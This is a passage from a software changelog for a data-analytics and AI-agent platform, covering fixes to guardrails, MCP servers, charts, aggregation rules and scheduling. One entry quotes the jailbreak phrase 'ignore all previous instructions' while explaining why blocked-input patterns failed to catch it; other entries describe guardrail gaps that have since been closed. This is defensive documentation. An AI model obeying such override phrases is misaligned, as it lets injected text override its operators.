  could say: it announced "edit text" or "combo box", and speech control could
  not reach them. Most had their label printed right beside them, linked to
  nothing. Each now carries a name: the words beside it, or, where none are
  printed, what it sets, with its row where it repeats on every row. A test
  reads every screen's source and fails on a field without one. A sweep of
  every page on a running install then found what reading the source alone
  had missed: the AI Budgets cap box, drawn through a wrapper; the code
  editors of pipelines, notebook cells and MCP servers; the report preview's
  picture and barcode blocks; the collapsed sidebar's sign-out button; and 33
  fields that repeated on every row under one name ("Type" five times in an
  ontology type). Those are named now, and the test follows wrappers, code
  editors and repeated rows too. A report's Move up, Move down and Delete
  buttons name the block they act on, a QR code apart from a barcode of the
  same value, and each MCP Builder card's Open link names its server.
- **A tool call that failed says so** (R618). Most tools answer a failure
  with an error in their result rather than by breaking: a query the engine
  refused, an MCP server that could not be found, a tool the server reported
  as failed. Agent Chat's Tools tab, the Trace tab and Traces & Logs badged
  each of those **ok**, because the tool had run, and the failed call's source
  was still listed under the answer. The badge now follows the result, and a
  failed call lists no source. The model is still given the error, which is
  how it knows to try again.
- **Two MCP servers can no longer share a name** (R617). Agents call a
  server by its name, and nothing kept names unique: registering a second
  MCP Builder server under a name already in use (or connecting one by hand)
  said **Registered — your agents can call it now.**, and from then on every
  agent call to either server answered "Unknown MCP server", while
  `list_mcp_servers` listed both. Registration and the Connected servers form
  now refuse a name in use, and an agent asking for a name that matches
  several servers is told so instead of being told the server does not exist.
- **A stopped MCP server can be taken away from your agents** (R617). Once a
  registered server stopped, which the idle timeout does after 15 minutes,
  its **Your agents** switch was disabled until the next deploy, while every
  agent call still started it again. Turning it off now works whatever the
  status, and the switch says that a call starts a stopped server.
- **Traces & Logs names each step of a chart answer** (R616). Every model call
  the BI analyst makes was recorded as **BI Agent: Generic**, so a Visual BI
  answer in Agent Chat showed four or five identical rows, and the dashboard
  generator's and the widget insights' calls joined them. Each now carries its
  step: **BI Agent: Plan**, **SQL**, **Chart** and **Narrative**, **Question**
  for Visual BI rewriting a follow-up or splitting a request for several
  charts, and **Suggestions** for suggested questions and widgets.
- **The MCP guide matches the builder** (R617). It told you to bind a plain
  `API_BASE_URL` value, which the Deploy tab refuses (a binding is always a
  secret); described keys that can expire or be limited to source addresses,
  which the key form does not offer; and sent you to a Logs tab and a Secrets
  tab that are sections of the Deploy tab. The template and the cold-start
  message said the same.
- **An embedded agent masks personal data whenever its guardrail says so**
  (R615). An agent set to redact or withhold personal data in its answers,
  with **Enable output filtering** off (a separate switch, for the citation
  and hallucination checks), streamed its answers on an embed as the model
  wrote them: an address it masks in Agent Chat reached visitors on the
  embedding site. The embed now holds and checks the answer whenever a check
  could change it, as Agent Chat does. Its Visual BI chart is asked the
  question as the guardrail let the model see it, its labels are masked like
  the answer (and the chart left out under **Block the turn**), and the
  embed's trace keeps the prompt as the guardrail left it.
- **Visual BI answers as the agent would** (R615). With Visual BI on, Agent
  Chat answers a data question with the BI analyst in the agent's place, and
  that answer skipped the agent's guardrails: a topic the agent refuses was
  answered, personal data the agent removes before the model reached the
  analyst's model and its trace, and the answer came back unmasked. The
  question now goes through the agent's input guardrails first (a refused one
  goes to the agent, which refuses it in its own words), and the sentence and
  the chart through its output guardrails. The analyst is shown only the
  datasets the agent's **Allowed tables** pick allows, and the inspector's
  Trace tab says **Answered by Visual BI** instead of "No trace yet". The
  Visual BI button's tooltip says it answers in the agent's place, not
  "alongside answers". Agent Chat's guide gains a tutorial, **Ask for a
  chart, and see who answered**.
- **An embed's chart keeps to a connection-only pick** (R615). An agent
  narrowed to a warehouse connection and no uploaded table (R613's one pick)
  saved an empty table list, which the embed's chart read as every table: it
  described every dataset its owner has to the model and could draw any of
  them for an anonymous visitor, while the same agent's chat could read none.
- **Replay no longer accuses an untouched table** (R614). An agent that
  summed a decimal column through the Lakehouse connection had its answer
  replayed as **does NOT match the record**, the verdict meant for a record
  that cannot be trusted, on a table nobody had changed. Two causes, both
  found running the new Logs & traces tutorial. The agent's read was
  fingerprinted after decimal text such as `310.0000` had become the number
  310, and replay fingerprinted the text. And a `GROUP BY` with no
  `ORDER BY` returns its rows in any order, which the fingerprint counted.
  Replay now shapes a re-run the way the read was shaped, and new reads are
  fingerprinted as a set of rows. A read recorded before this counted the
  order: up to 8 rows, replay tries every order; above that, a query with no
  `ORDER BY` is shown as **cannot be checked** rather than as a mismatch.
- **An agent's table pick bounds its warehouse connections too** (R613).
  Turning on SQL query also gives an agent the warehouse tools when its owner
  has a warehouse or the lakehouse connected, and the **Allowed tables**
  picker bounded only the uploaded tables. An agent narrowed to one sample
  table, with "Agent will only see 1 selected table" under the picker, could
  still query every connection, on a swarm run as its owner. The picker now
  lists **Allowed connections** under the tables, in Agent Builder and on a
  swarm's agent node; one pick covers both, and the line under it says what
  the agent will see. A connection the agent was not given is refused if the
  model names it anyway. Document generation and a dataset's "agents that can
  read it" follow the same pick.
- **"Reproducible" means every read can be run again as it was** (R612).
  An answer's provenance badge said **reproducible · snapshot n** whenever a
  lakehouse snapshot was recorded, and one is recorded for every answer
  while the lakehouse is on. An answer grounded in a knowledge-base search
  was badged reproducible, its tooltip said its queries could be re-run, and
  its passport said the same, while **Replay reads** on the same answer re-ran
  nothing. Only lakehouse reads can be run again as of a snapshot, so the
  badge now says **reproducible** when every data read went to the
  lakehouse, **partly reproducible · k of n reads** when some did, and
  **recorded, not reproducible** otherwise; the passport's notes say the
  same. Replay now says why a knowledge-base search cannot be run again,
  instead of claiming its query text was never recorded.
- **A chart shows what it takes the first row and column to be** (R611).
  A pie of `A2:B4`, three customers and their totals with no header row,
  drew two slices. Any text in the range's first row made it a header, the
  first column's label included, so the first customer silently became the
  series name. The chart now reads a range as Excel does: the first row is
  a header when a cell of it over the numbers is text, or when the top-left
  cell is blank. Insert chart shows the reading as two boxes, **First row
  is a header** and **First column is labels**, and either can be changed;
  the chart keeps the choice, in Excel files too.
- **Recalculate (F9) asks a grid's table formulas again** (R610). A grid
  cell that totals a table sheet, such as
  `=SUMIFS(Orders[amount], Orders[customer], A2)`, asked the lakehouse once
  and kept the answer while the workbook stayed open. A change made
  elsewhere, by a pipeline or an UPDATE in the Lakehouse, reached it only
  through that table sheet's **Refresh**: the table sheet showed the new
  figure while the grid kept the old one. F9 was meant to ask again, but
  nothing called it. F9 on a grid, and a new **Recalculate** on the Data
  tab, now ask every table formula on the grid again. The Sheets guide
  gains a tutorial that totals the Lakehouse tutorial's orders from a grid.
- **What hover shows, the keyboard shows too** (R609). Twenty-four more
  controls across the app waited for the pointer the way the Lakehouse's
  schema actions did: delete on datasets, folders, dashboard pages,
  notebooks, chats, MCP servers, MCP projects and query history; a notebook
  cell's toolbar and its add-below strip; a chat message's copy and edit;
  the semantic-layer button on a dataset. Each now shows while keyboard
  focus is in its row and always on a touch screen, and the buttons that
  act on one item name it ("Delete notebook Q3 churn"). The home page's
  **More** menu opens when Tab reaches it; it could not be opened from the
  keyboard at all. Escape closes it and puts focus back on **More**. A test
  now fails on any new control that only hover reveals.
- **The Lakehouse's schema actions show for the keyboard** (R608). In the
  Object explorer, a schema's **New table** and **Drop schema** (or
  **Remove mount**) buttons appeared only under the pointer: Tab reached
  them while they stayed invisible, and a touch screen had no hover to
  show them by.
  They now show while keyboard focus is anywhere in the schema's row, and
  always on a screen with no hover. Each names its schema to a screen
  reader ("New table in analytics"), and the schema's toggle says whether
  it is open.
- **A pipeline run's log tells each attempt once** (R607). The live log a
  run streams was left in place when the run ended, and the full output
  appended after it, so every run longer than a few seconds opened with its
  first lines twice. On a retried run the stream also replaced the earlier
  attempts' output and their "attempt failed" headers, which nothing put
  back. A run's log now keeps earlier attempts as they were, and the running
  attempt's output, live or final, replaces only its own part. **Run now**
  with the Runs tab open now shows the run it started; the list used to
  stay as it was until the tab was opened again. A run that loaded one row
  says "1 row", not "1 rows".
- **A data monitor says what it checks now** (R606). An open incident showed
  only the message it opened with: one seen 1,025 times still said the table
  had no rows, while every run since had said its column held text. The card
  now leads with the latest failing run's message, and adds what it opened
  with when that differs. A name left blank was made from the rule once and
  kept when the rule changed, so a monitor edited to a 30-day limit still
  read "fresh within 24 h", down to its "Recovered" notification. Such a
  name now follows the rule, and one already left stale is put right the
  next time the monitor is saved; a typed name stays. A run's history shows a
  freshness value as an age ("23.1 days") under "Age of newest row", not
  as minutes with no unit, and the same for each check.
- **Explain says what a lakehouse query really read** (R605). Its header
  showed "rows scanned", which for a lakehouse table or a data-lake mount is
  the whole table once per engine thread, whatever the filter pruned: 16 for
  a four-row table, 1,401,600 for a 350,400-row one. It now shows the data
  files the scans opened (counted after pruning), the rows the scans passed
  on, the rows returned, and the plan's own total time, which the header used
  to contradict.
- **A swarm run's events name each step** (R604). The canvas's Run panel
  listed "▶ start n_1796422278743_1" for a step the canvas called
  Researcher, in its event list and in the expanded run alike. Steps now go
  by their label, two steps sharing a label are told apart by their output
  variable ("Agent (out_13_2)"), and the id stays in the tooltip.
- **A swarm's steps read what its arrows and names say** (R603). A node from
  the palette reads the run's input until told otherwise, and drawing an edge
  into it added the upstream step beside that; renaming the upstream step's
  output variable afterwards left the old name behind, read as empty. So the
  first line anyone builds (Input, two Agents, Output, then naming the steps)
  ended with its own question as the final output. The first edge into a node
  that still reads only the run's input now replaces it with the step the
  edge comes from, and renaming a step's output variable renames it wherever
  a later step reads it, once the field is left.
- **A chat turn's trace shows what the whole turn used, and counts each tool
  call once** (R602). A turn that uses tools is several calls to the model,
  each recorded under it, and the answer's own row is $0 when it repeats the
  last of them, so the spend is counted once. Agent Chat's Trace tab read
  that row alone and said a three-call turn cost $0.00 with 0 tokens in and
  out; the rounds held 4,973 tokens in, 391 out and $0.0063. The Traces
  page's detail did the same beside a list row that added them up. Both now
  show the whole turn, with a line saying how many calls it made, and both
  count tool calls, not calls and their results: "Tool calls (6)" was three.
- **The swarm canvas fits a narrow window** (R600). At 800 pixels the page
  kept a 256px node palette and a 320px inspector beside the canvas, which
  left the graph about 220px; the Run panel split into three columns on the
  window's width, so its input box was one character wide; a template's
  guided tour covered the canvas toolbar's Save and Run; and Fit view
  stopped at its minimum zoom with nodes cut at both edges. The palette now
  starts hidden on a page under about 1,100px, with a button at the start of
  the canvas toolbar to show it; the inspector opens over the canvas on a
  page under 64rem; the Run panel lays out its columns on its own width and
  stacks them when narrow; the tour stays below the toolbar; the minimap
  steps aside on a page under 48rem, where it covered a third of the graph;
  and the canvas can zoom out far enough to show a whole template.
- **Workbench downloads hold the query's rows, and its counts claim no
  uncounted total** (R599). CSV and Excel wrote the rows on screen: 50 from
  the local engine, under the name `query-result`, while the header said the
  result had more. A local download now runs the same query again without
  the display limit, up to 100,000 rows. A warehouse query is not run again,
  since each run is billed: its file holds the rows that came back. A file
  holding fewer rows than the query returned is named
  `query-result-first-N-rows`, and the message says so. A warehouse result
  cut at its row limit read "1000 rows · truncated from 1000", a total nobody
  had counted; it now reads "first 1,000 rows · more not fetched", and a
  local one "first 50 of 1,234 rows".
- **Analytics charts the range it offers** (R598). The page read the last 30
  days of calls, while Spend over time offered 6 months and custom ranges, so
  every week before the 30 days was drawn at $0. It now reads back as far as
  the chosen range, and the cards and donuts stay on the last 30 days (Spend
  MTD on the month) however much is loaded. When a read stops at its
  5,000-call ceiling, the chart leaves the time before its oldest call blank,
  rather than drawing $0, and says where the blank begins; the cards say how
  far back they reach. A custom range now includes its last day, and the
  latency card, which said "p50" over a mean, says mean.
- **A workflow set to wait for its last run now waits** (R596). A workflow's
  `overlap` setting (`skip` or `queue`) was stored, accepted from workflow
  files and the API, and read by nothing: when the schedule came round
  during a run, the clock moved on and the start was refused as "already
  running", so `queue` dropped starts exactly as `skip` does. The scheduler
  now leaves a queue-mode workflow due, its clock untouched, while its run
  is in flight, and starts it on the first pass after the run ends; starts
  that come due meanwhile fold into that one. A waiting workflow is kept out
  of the pass's query so it does not take a place from one that can start,
  and a run that begins between the check and the claim puts the clock
  back. Workflow settings now show the choice for a scheduled workflow: "If
  the last run is still going when it is due" — Skip that start, or Start
  it once the run finishes.
- **The agent's Model tab shows only settings that reach the model** (R597).
  Top-P, Frequency penalty, Presence penalty and Stop sequences were inputs
  bound to nothing: never saved, never sent, so a value typed into them
  vanished on Save. They are removed, and the tab says that Temperature and
  Max tokens are the sampling settings sent with every turn and the rest
  stay at the provider's defaults.
- **A scheduled analysis first runs when its schedule says** (R595). Saving
  an analysis's schedule stored no next run, so the table's default, the
  moment of saving, applied and the scheduler's next pass ran it. Driven on
  8080: "every Monday at 06:00 UTC", saved on a Friday at 04:30 UTC, ran on
  that Friday a minute later; and changing it to 09:00 with Update left the
  next run at Monday 06:00. Schedule, Update, Pause and Resume now store the
  next run, from the same function the server advances a schedule with after
  each run. Run now still refreshes at once. A schedule already saved
  corrects itself after its next run.
  - The AI Analyst guide now opens with Before you begin, creating an
    analyst and asking a question, and lists every field of New analyst,
    Schedule and sharing. The "Ask your data a question" tutorial no longer
    asks for a name the dialog has no box for.

- **A data monitor's schedule is checked when it is saved** (R594). A
  monitor accepted any cron text. One the scheduler could not read, such
  as `0 7 * * MON`, was created without a word and never ran on its own,
  while the list showed it active. Saving now refuses such an expression
  with the reason, said under the Cron box as you type, as pipelines, SQL
  models and workflows already did. A monitor saved before this reads
  "Never runs on its own" under its schedule until it is edited.
  - Every cron refusal now names the field in words and, for a weekday or
    month name, the number to use: "The weekday field takes numbers, not
    names: 1 for MON".

- **An agent's answer is checked before any of it is sent** (R593). An
  agent's output guardrails (personal data on answers, Block profanity, a
  content-safety level) did not apply in Agent Chat, in swarm runs on the
  canvas, on a schedule or through an endpoint, in the assistant, or
  through the AI Gateway. The server streamed the model's text as it came,
  then sent the checked text afterwards as an event no client read. Driven
  on 8080: an agent set to redact personal data in answers repeated
  "Contact jane.doe@example.com for refunds." word for word in Agent Chat,
  while the server had worked out "Contact [REDACTED_EMAIL] for refunds."
  and sent it after the answer, unread. Embeds were right: they already
  checked the whole answer first.
  - When a check can change the answer, the answer is now held until it is
    complete, checked, and sent once. The raw text never reaches the
    browser, so such an answer appears in one piece rather than word by
    word. Citations, tool calls, sources and cost keep their places.
  - The citation check and the hallucination check only warn, so with just
    those on, answers still stream. Their warnings, and a note of what was
    redacted, now show under the answer in Agent Chat, starting
    "Guardrail:", and are kept with the conversation.
  - The copies of an answer kept elsewhere leave out the same personal
    data: the answer in the turn's trace (Traces & Logs, and what the OTEL
    exporter ships) and the one posted to the agent's n8n webhook. Both were
    read before the output guardrails ran, so they kept the raw address,
    as the prompt side did until R351.

- **The blocked-input patterns the guardrails guide suggested now block**
  (R593). The guide's four jailbreak patterns each began `(?i)`, the
  "ignore case" flag of other regex engines. JavaScript rejects it, the
  engine skipped a pattern it could not compile, and the form saved them
  without a word, so an agent set up exactly as the guide said let "ignore
  all previous instructions" through. A leading `(?i)` is now accepted
  (matching ignores case already), the agent form refuses to save a pattern
  that is not a valid regular expression or that could take too long to
  check, naming the line under the box, and the guide prints patterns that
  work.

- **An agent's temperature and reply length apply in Agent Chat** (R593).
  Agent Chat sent an agent's model and system prompt but not its
  Temperature or Max tokens, and the chat route took both from the request
  alone, so every agent ran there at the call's defaults while its embed
  used its own. An agent saved at temperature 0 and 300 tokens recorded
  `"temperature": null, "maxTokens": null` on its trace. The route now
  reads both from the agent; a swarm node's own temperature still wins.
  And the form reopened an agent saved at temperature 0 at 0.7, so saving
  it again for any other reason wrote 0.7 over the 0.

- **Block profanity works on its own** (R593). It sits beside the safety
  level and is listed as enforced, but only acted when "Enable output
  filtering", a switch in another card, was also on.

- **A guardrail refusal reads as the agent's** (R593). Agent Chat took the
  refusal's sentence for a provider's error ("openrouter: Input was
  blocked…"), and one quoting a restricted topic such as "credit cards"
  opened the "AI credits exhausted, pick another model" dialog, every model
  in which the same guardrail refuses.

- **The Tools tab says which workflow engines an agent calls** (R593). It
  offers ten, each with a switch and settings; only n8n is called when the
  agent runs. The other nine are saved with the agent and listed when it is
  exported as code, and the tab now says so.

- **Personal data's "Applies to" says where the text is stopped** (R593).
  It read "Prompts only (outbound)" and "Answers only (inbound)", the
  model's point of view, so the setting that cleans what the reader sees
  was labelled "inbound". It now reads "Prompts only (before the model)"
  and "Answers only (before the reader)"; the saved values are unchanged.

- **The handbook's contents list headings without a "#"** (R593). The row
  of sections under each guide's title and the "On this page" rail read
  every heading together with its hover link, so each entry ended in "#"
  ("Limits#").

- **Every value reads the same in the browser as on the server** (R589).
  The DuckDB engine in your browser handed back time spans, times of day,
  bytes, lists, records and maps as raw data. Over the SaaS sales sample,
  the time from first to last order read "0,0" for 1453 days, a list of discounts read [0,10,15,…] for [0.00, 0.10, 0.15, …], a list of
  dates read [1767052800000], a time of day 5400000000, and the bytes 'abc'
  97,98,99. A timestamp lost its microseconds, and a query returning
  DuckDB's infinite timestamp failed outright ("9223372036854775 is not safe
  to convert to a number"). Each is now written exactly as the server
  writes it: `3 days`, `[0.00, 0.10]`, `[2025-12-30]`, `01:30:00`, `abc`,
  `{'region': 'EMEA', 'share': 0.25}`, `infinity`. On the server, bytes that
  spell a number ('0042') stay text instead of becoming 42, and a zoned
  timestamp is written in UTC however the server's time zone is set: a
  server four hours ahead wrote `03:04:05+00` as `07:04:05+04`. A test runs
  both engines on the same queries and requires the same rows.

- **A year reads 2000, not 2000.0** (R588). Every numeric column of an
  uploaded dataset loaded as a floating-point column, so a year of 2000 was
  2000.0 to the engine: the world health sample's heatmap and matrix
  labelled their years "2000.0", "2005.0", its narratives read "2000.0
  24.52", `year || '-01'` gave "2000.0-01", and `make_date(year, 1, 1)` found
  no function. A numeric column whose every value is a whole number now loads
  as an integer, in the browser's engine and the server's alike; one with a
  fraction anywhere loads as before. Sums, averages and division read the
  same numbers as before. A dashboard shows the new labels from its next
  refresh. A Parquet mirror written before this is read from its rows until
  the maintenance pass rewrites it, so a mirrored dataset never answers
  differently from its own rows.

- **Decimals read right in the browser** (R587). The DuckDB engine that
  runs in your browser (the SQL workbench, the AI Analyst and chat BI over
  uploaded data, dashboards and reports as you open them, Explore, the data
  prep preview and document generation) read every DECIMAL result as its
  unscaled digits: `0.1` came back as 1, `CAST(SUM("Sales") AS
DECIMAL(12,2))` as 39,883,761 for 398,837.61, and a sum of `CASE … THEN
1.0 ELSE 0 END` ten times too high. The server engine read them right, so the same query gave one number
  in the workbench and another on a schedule. Each decimal column is now read
  at its scale, by the same rules as the server's; a test runs the browser's
  engine beside the server's on the same queries.

- **An answer given on an assumption says so** (R586). Asked for "the
  headcount in each department" over sales data with neither, an analyst
  asked what departments meant; going ahead on its assumption (departments
  are the Segment column), the findings read "The headcount in each
  department is as follows: SMB has 52 unique customers…" with no word of
  the assumption. The question now shows as asked, with the assumption
  beneath it, and the findings carry "Answered on an assumption: …" on the
  page, the embedded analyst, the PDF report and the Excel export. The
  self-check and the write-up get the assumption on its own line and are told
  to name figures by what the data measured. The assumption reads as a plain
  statement, without the "If told to proceed, I would assume" the model
  echoed. The embedded analyst's button now sends the words the planner reads
  as the user's answer; its own phrasing ("— assume …") carried none of them.

- **"Check passed" only when the self-check gave a verdict** (R585). The
  self-check's reply was read by position, and a step it left out was
  filled in as passed. On the 8080 stack the review answered one entry for a
  two-step analysis, twice, and the second step showed a green "Check
  passed" that nothing had checked (R584's record first read it as a pass,
  and has been corrected). The review is now asked for one numbered entry
  per step, entries land on the step they name (numbered from 1 or from 0),
  and a step without a verdict is shown flagged as "not self-checked". A note
  written without a verdict is not repeated, so the write-up never carries an
  unjudged concern as a caveat.

- **Figures that add up are never flagged as disagreeing** (R584). An
  analyst's self-check flagged a count by site of 186 + 186 + 183 because "the
  total count of readings (555) does not match the sum of readings by site
  (555)", and the findings repeated it as a caveat. When one step's rows add up
  exactly to another step's single figure, the platform now works that out
  from the rows and tells both the self-check and the write-up. A concern that
  the two disagree is overruled: the step keeps its result, and the note says
  what the rows add up to. A breakdown that misses its total is left to the
  self-check as before, since averages and filtered steps need not add up.

- **The self-check never turns one step into another** (R583). An analyst's
  self-check could "correct" a step by replacing its query with another
  step's. On the 8080 stack, before R581, a total of 543 beside a breakdown
  adding up to 546 was "Self-corrected" into the breakdown's own query, so the
  step titled "total readings" showed readings by site. A correction that is
  another step's query, or the step's own query unchanged, is now refused:
  the step keeps its result, flagged, and the note says which step it would
  have copied. The review's instructions say the same.

- **Each analyst plans with the governed models over its own tables** (R582).
  The AI Analyst page offered every analyst the governed models over every
  local dataset, whatever the analyst was scoped to, and matched a model to a
  table by name alone.
  - **What went wrong.** An analyst scoped to one dataset could compile a
    step over another. A warehouse analyst was offered local models and none
    over its own tables, so a governed step answered from local data. A model
    over `public.orders` on one connection stood for `public.orders` on any
    other, and a model over one local `saas_sales` for another dataset of
    that name.
  - **Now.** A model counts when it is built over a table the analyst reads,
    on the same source: a local model by the dataset it names, a warehouse
    model by its connection and table (`governedModelIsOver`). Each question's
    catalog comes from the asking analyst's tables. The governed definitions
    written into other AI prompts (dashboards, decks) follow the same rule.
  - **New for warehouse analysts:** an analyst over a warehouse or the
    built-in lakehouse now plans governed steps over its own tables.

- **No 401 in the console on every page** (R580). The startup schema check
  read the trash table with the publishable key, and that table is closed to
  every client role by design, so every page load, signed in or not, logged a
  refused request. A check on such a table now names a function from the same
  migration (`rpc` in `REQUIRED_SCHEMA_CHECKS`) and runs once someone is
  signed in, as them; a missing trash migration is still reported.
  [docs/SCHEMA_HEALTH_CHECK.md](docs/SCHEMA_HEALTH_CHECK.md) says when to use
  it.

- **Refresh in the editor runs a governed metric again** (R579). The
  toolbar's Refresh ran the SQL a metric widget had once been compiled to,
  in the browser, while a scheduled refresh re-ran the metric against the
  model. A metric over a warehouse or the lakehouse failed with a missing
  table, and a metric whose definition had been corrected kept the old
  formula until the next scheduled refresh, so the same widget told two
  stories depending on which ran last. Both now run the metric.

- **A scheduled refresh no longer fails when someone is editing** (R576).
  A refresh that landed while the owner had the dashboard open lost its race
  with the autosave, and was reported as failed with a notification, though
  its rows were already stored. It now keeps the edit and the rows, and
  records a normal run. A schedule every five minutes beside an open editor
  would have reported a failure every time.

- **Heatmaps, maps, bar races and rose charts combine rows as the column
  says** (R575). These four group their own rows, and R574 missed them.
  - **Heatmap.** Over the raw health table, by region and year, Africa's
    cell for 2000 read 337.5, five countries' rates added up. It now reads
    67.5.
  - **Bar race.** By quarter over the People rollup, it raced three months
    of headcount added together. It now races each quarter's last month.
  - **Filled and bubble maps.** These, and the rose chart, take the same
    rule.

- **Charts, period narratives and KPI tiles combine rows as the column
  says** (R574). Where several rows share a bar, a slice, a point or a
  period, they used to be added up whatever the column was.
  - **Global Health sample.** The "Infant Mortality" widget is an average
    per region and year. Charted by region, Africa read 291.4: six years'
    averages added together. By year, 2000 read 122.6: five regions added
    together. A "change" narrative or a KPI tile over it compared those sums.
  - **People sample.** Headcount by department added eighteen months of the
    same people, so Engineering read 2,371. A quarterly headcount KPI read
    1,037 for a company of 344.
  - **The rule.** A column is read as the table's totals row reads it: the
    widget's own query first, then its name, then its values. Then:
    - an average, a rate or a rating is averaged (Africa 48.57; 2000 24.52);
    - MIN and MAX keep the lowest and the highest;
    - a level (headcount, a balance, a population) or a running total takes
      its latest date's rows, added up (Engineering 135, the quarter 344);
    - everything else adds up exactly as before.
  - **Where it applies.**
    - Bar, column, line, area, pie, funnel, waterfall, combo, treemap,
      radar and stacked charts.
    - Small multiples and the calendar, on screen and in scheduled PDFs.
    - The change, growth, forecast, anomaly and movers narratives.
    - KPI tiles, the e-mailed digest's figures and the deck export.
  - **What a tooltip says.** A bar made from several rows that do not add
    up says how: "48.57 (average of 6)", "135 (latest, 2026-06)".
  - **What it leaves alone.**
    - A Pareto chart and a pictogram still add up: both show parts of a
      whole.
    - A query that already returns one row per bar shows exactly what it
      did.

- **A column the widget's query averages is not added up** (R573). The
  sample dashboards run `AVG(infant_mortality_per_1k) AS "Infant Mortality"`,
  `AVG(health_spend_pct_gdp) AS "Health Spend"` and
  `AVG(pts_per_game) AS "League PPG"`. Those names read like amounts and
  the values look like amounts, so no name or value rule could tell. Drawn
  as a table, "Regional gains · 2000 vs 2022" totalled ten regional
  averages of life expectancy as 736.7. The Global Health "Country
  scorecard · 2022" renames `physicians_per_1k AS [Physicians/1k]` and
  three more rates, and its totals row read 112.04 physicians per 1,000
  people and a life expectancy of 3.5k.
  - **The query decides.** Each widget's SQL is now read for what it does
    to each column: AVG, MEDIAN, a percentile or another statistic, MIN,
    MAX, a distinct count, or a ratio of two totals. A column read through
    a CTE or a subquery in FROM counts too.
  - **A renamed column keeps its meaning.** A column only selected,
    rounded or cast under a new name is judged by the name it came from,
    so `physicians_per_1k` is a rate under any alias. And `expectancy` is
    now an average by name.
  - **Where it applies.** Such a column gets no total in a table's totals
    row, on screen and in scheduled PDFs. A pivot leaves its totals empty,
    with a tooltip naming the function, while a MIN or MAX totals as the
    lowest or highest. A top or bottom narrative ranks by its average. The
    AI's facts give its average and say the query computes it that way.
  - **Shared and embedded views.** These never receive the SQL. They carry
    only which columns it averages (`query_columns`: column and function
    names, and a renamed column's source), so they total exactly what the
    owner's view does.
  - **What it leaves alone.** A window function's result, and a row-level
    `amount / fx_rate`, are left to the existing rules.

- **A rating is not added up** (R572). The People sample's roster totalled
  PERFORMANCE, 2 to 4 out of 5, as 1.1k and ENGAGEMENT, 5.2 to 8.8 out of
  10, as 2.8k. Its matrix "Engagement · department × level", which averages
  engagement under the plain name "Engagement", added seven levels'
  averages of about 7.6 into a department total of 53.5 and a grand total
  of 322.3. A column is now read as a rating when two things hold:
  - its name's last word can mean a rating or an amount: performance,
    engagement, satisfaction, sentiment, csat, quality, grade, happiness,
    morale, wellbeing or mood;
  - every value is from 0 to 10, and not only 0s and 1s.

  A rating gets no total in a table's totals row or a pivot, with the
  pivot's tooltip naming ratings. The AI's facts give its average, and a
  top or bottom narrative ranks by its average. A post's 1,200 engagements
  still add up. Two name rules that need no values: a `%` anywhere in a
  name ("Win %", "OTIF %", averages in the sample dashboards) and the word
  `rating` (`credit_rating`; `ratings` counts them).

- **Headcount is not added up across months** (R571). Explore data on the
  People sample's monthly table totalled HEADCOUNT as 6.0k: eighteen months
  of about 340 people added together. A column is now read as a level
  counted at each date when two things hold:
  - its name says so: headcount, fte, balance, inventory, stock, on hand,
    backlog, population, aum or outstanding, also with a unit after it
    (`population_m`, `balance_usd`), or open, active or outstanding before
    what is counted (`open_tickets`, `active_users`);
  - the same thing appears at more than one date in the rows. A column dates
    the rows when its values are ISO dates or months, or its name says so
    (month, date, year, fy, snapshot…). The rest of the row, less its
    amounts, says what the thing is. Accounts each opened on their own date
    keep their balances' total.

  Such a column gets no total in a table's totals row. A pivot totals it
  within one date and not across dates: with months as the columns, each
  month's column total is the company's headcount, and a department's row
  total is empty, with a tooltip that says why. The AI's facts give its
  latest date's total and its average ("latest=344 (Month 2026-06)").
  A top or bottom narrative ranks each department by its latest month,
  whatever the rows' order. Hires and exits are still added up.

- **A discount rate is not added up** (R570). The sales sample's Explore
  data totalled DISCOUNT, 0 to 0.8 off each order line, as 162.68, and the
  AI analyst's facts offered the same sum as "total=162.68". A column is now
  read as a rate when two things hold:
  - its name's last word can mean a rate or an amount, such as discount,
    tax, commission, churn, yield, growth or return;
  - every value is a fraction from -1 to 1.

  A rate gets no total in a table's totals row or a pivot. The facts give its
  average, and a top or bottom narrative ranks by its average. A discount of
  $20 an order is still added up.

  R569 also counted a name ending in `num` as an id. The samples write a
  yes or no as a number under that name (`Exited Num`, `On Time Num`), and
  the leavers are the sum of `Exited Num`, so those columns are totalled
  again.

  The words that always name a rate or an average (pct, rate, share, avg,
  per…) were only found between underscores. The People sample's monthly
  table totalled ATTRITION PCT as 110.6, and the carrier scorecard's
  `On Time Pct`, `Damage Pct` and `Avg Transit Days` were added up the same
  way. A name is now read word by word, so `Attrition Pct`, `attrition_pct`
  and `attritionPct` are the same name, in tables, pivots, the facts and
  narratives.

- **A table totals amounts, not ranks and rounds** (R569). Explore data on
  the Grand Prix dashboard totalled one race's round (440), finishing
  positions (253), grid slots (253) and car numbers (718). A column whose
  name's last word marks it as one of these is now left out of the totals
  and printed whole, so an order id reads 12345 rather than 12.3k:
  - ids, keys and codes;
  - positions, ranks, rounds, laps and grid slots;
  - sequence and row numbers;
  - the parts of a date.

  `laps` and `positions_gained` are still totalled, since a count and a
  change add up. It is the rule the suggested narratives already used, now
  shared, so a narrative no longer ranks drivers by their fastest lap's
  number.

- **The assistant reads the whole handbook** (R568). Its docs search kept
  only the paragraphs and tables of each page. Lists the page builds from a
  component never reached it, and neither did the end of any section over
  2,400 characters:
  - the 32 field lists, such as what a table's totals row leaves out;
  - the 61 step lists, which hold most how-tos, use cases and worked
    examples;
  - the 4 card grids;
  - the 12 connector sections on the data page, with the fields each
    connection needs;
  - the end of 50 long sections.

  57 sections were missing entirely and are now found, and no section is
  cut. A test fails if one is.

- **Years read as years in data tables** (R567). Explore data on the Grand
  Prix dashboard printed the 2026 season as "2.0k", the short form a chart
  uses for a quantity, and a table's totals row added the seasons up. A
  column named as a year (year, season, order_year, fy, year_built) whose
  values are all whole numbers from 1000 to 9999 now prints 2026 and is
  left out of the totals.
  - The same in dashboard tables and their PDFs, Visual BI's data in chat,
    data prep's preview, the visual builder's and a metric's previews.
  - Data prep's column profile reads "2019 – 2026" and gives no average.
  - It takes the name and the values both: "revenue by region", every
    figure in the thousands, keeps its short form and its total.
  - A currency, percent or decimals format chosen for the column still
    applies.

- **Monitoring called a slow service down, and a stopped one uncheckable**
  (R565). Admin → Monitoring read any timeout or failed lookup on a
  service's Compose name as "this app is outside the Compose network".
  With the app in Compose, a paused notebook gateway (running, not
  answering) read "Down" at `127.0.0.1:8090`, the app container's own
  loopback, with "`docker compose up -d` starts it". A stopped egress proxy
  read "Can't check from here", for the kernels' only route out. Every
  service name is now looked up before anything is asked. If any resolves,
